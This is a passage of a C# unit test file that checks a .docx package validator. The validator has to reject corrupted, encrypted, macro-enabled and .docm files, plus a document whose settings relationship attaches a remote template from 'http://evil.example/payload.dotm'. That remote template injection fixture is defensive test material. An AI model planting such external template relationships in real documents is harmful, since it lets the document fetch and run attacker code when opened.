        Assert.NotNull(draftCommit.CreatedDraftId);
        Assert.Equal(0, draftCommit.UpdatedSectionCount);

        await using var db = await h.Db.CreateDbContextAsync();
        var ch1 = await db.ResearchDocumentSections.FirstAsync(s => s.Id == h.Ch1Id);
        Assert.Contains("Modern software telemetry", ch1.PlainTextSnapshot);
    }

    [Fact]
    public async Task PackageSecurityValidation_RejectsCorruptedEncryptedMacroTraversalAndUnsafeExternalRels()
    {
        using var h = await CreateHarnessAsync();

        // 1. Corrupted bytes
        var corruptPath = Path.Combine(h.Scope.RootDirectory, "corrupt.docx");
        await File.WriteAllBytesAsync(corruptPath, Encoding.UTF8.GetBytes("NOT A ZIP FILE"));
        var r1 = await h.RoundTrip.ValidateDocxPackageAsync(corruptPath);
        Assert.False(r1.IsValid);

        // 2. Encrypted OLE header
        var encPath = Path.Combine(h.Scope.RootDirectory, "encrypted.docx");
        await File.WriteAllBytesAsync(encPath, [0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]);
        var r2 = await h.RoundTrip.ValidateDocxPackageAsync(encPath);
        Assert.False(r2.IsValid);
        Assert.Contains(r2.Errors, e => e.Contains("encrypted", StringComparison.OrdinalIgnoreCase));

        // 3. Macro-enabled payload (vbaProject.bin)
        var macroPath = Path.Combine(h.Scope.RootDirectory, "macro.docx");
        using (var zip = ZipFile.Open(macroPath, ZipArchiveMode.Create))
        {
            var docEntry = zip.CreateEntry("word/document.xml");
            await using (var sw = new StreamWriter(docEntry.Open())) await sw.WriteAsync("<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body/></w:document>");
            var vba = zip.CreateEntry("word/vbaProject.bin");
            await using (var sw = new StreamWriter(vba.Open())) await sw.WriteAsync("VBA");
        }
        var r3 = await h.RoundTrip.ValidateDocxPackageAsync(macroPath);
        Assert.False(r3.IsValid);
        Assert.Contains(r3.Errors, e => e.Contains("Macro", StringComparison.OrdinalIgnoreCase));

        // 4. Unsafe external relationship (remote template injection)
        var extRelPath = Path.Combine(h.Scope.RootDirectory, "extrel.docx");
        using (var zip = ZipFile.Open(extRelPath, ZipArchiveMode.Create))
        {
            var docEntry = zip.CreateEntry("word/document.xml");
            await using (var sw = new StreamWriter(docEntry.Open())) await sw.WriteAsync("<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body/></w:document>");
            var relEntry = zip.CreateEntry("word/_rels/settings.xml.rels");
            await using (var sw = new StreamWriter(relEntry.Open()))
                await sw.WriteAsync("<?xml version=\"1.0\"?><Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\"><Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" Target=\"http://evil.example/payload.dotm\" TargetMode=\"External\"/></Relationships>");
        }
        var r4 = await h.RoundTrip.ValidateDocxPackageAsync(extRelPath);
        Assert.False(r4.IsValid);
        Assert.Contains(r4.Errors, e => e.Contains("Unsafe external relationship", StringComparison.OrdinalIgnoreCase));

        // 5. Disallowed .docm extension
        var docmPath = Path.Combine(h.Scope.RootDirectory, "test.docm");
        await File.WriteAllTextAsync(docmPath, "x");
        var r5 = await h.RoundTrip.ValidateDocxPackageAsync(docmPath);
        Assert.False(r5.IsValid);
    }
}
